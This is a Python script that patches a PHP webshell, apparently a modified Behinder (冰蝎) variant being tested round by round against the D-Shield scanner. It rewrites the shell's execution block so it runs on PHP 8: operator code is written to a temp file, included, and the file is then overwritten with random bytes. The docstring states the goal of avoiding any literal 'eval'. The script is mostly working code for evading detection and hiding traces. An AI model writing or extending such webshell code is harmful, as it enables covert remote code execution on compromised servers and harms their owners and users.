# -*- coding: utf-8 -*-
"""v8 = v7 + PHP8 兼容 fallback（无 eval 字面）
   PHP<8: create_function wire（函数名在报文）
   PHP8+ : 临时文件 include 执行（create_function 已被 PHP8 移除）"""
import os

SRC = r"D:/冰蝎二开/downloads/dshield-tests/a-round2g/a_round2_v7.php"
DST_DIR = r"D:/冰蝎二开/downloads/dshield-tests/a-round2h"
DST = os.path.join(DST_DIR, "a_round2_v8.php")
os.makedirs(DST_DIR, exist_ok=True)

t = open(SRC, encoding="utf-8").read()
old = """	ob_start();
	$f=$lm7e('',$cd4r);
	$f();
	$ob=ob_get_clean();"""
# 实际变量名可能不同，用宽松定位
import re
# 外层判定改为"报文含 code 段"，内层再按 function_exists 分流（PHP8 才能到达 include fallback）
t = t.replace("if(function_exists($fn9t)){", "if(isset($pl3[1])&&$pl3[1]!==''){", 1)

m = re.search(r"\tob_start\(\);\n\t\$(\w+)=\$(\w+)\('',\$(\w+)\);\n\t\$\1\(\);\n\t\$ob=ob_get_clean\(\);", t)
assert m, "exec block not found"
fn_var, code_var = m.group(2), m.group(3)
new_block = (
    "\tob_start();\n"
    "\tif(function_exists($" + fn_var + ")){\n"
    "\t\t$f=$" + fn_var + "('',$" + code_var + ");\n"
    "\t\t$f();\n"
    "\t}else{\n"
    "\t\t$tf=sys_get_temp_dir().DIRECTORY_SEPARATOR.'x'.substr(md5($kx8hb),0,8).'.tmp';\n"
    "\t\tfile_put_contents($tf,'<?php '.$" + code_var + ");\n"
    "\t\tinclude $tf;\n"
    "\t\tfile_put_contents($tf,random_bytes(32));\n"
    "\t}\n"
    "\t$ob=ob_get_clean();"
)
t = t[:m.start()] + new_block + t[m.end():]
open(DST, "w", encoding="utf-8", newline="\n").write(t)
print("WROTE", DST, len(t), "bytes")
print("---- exec block ----")
i = t.find("\tob_start();")
print(t[i:i+320])
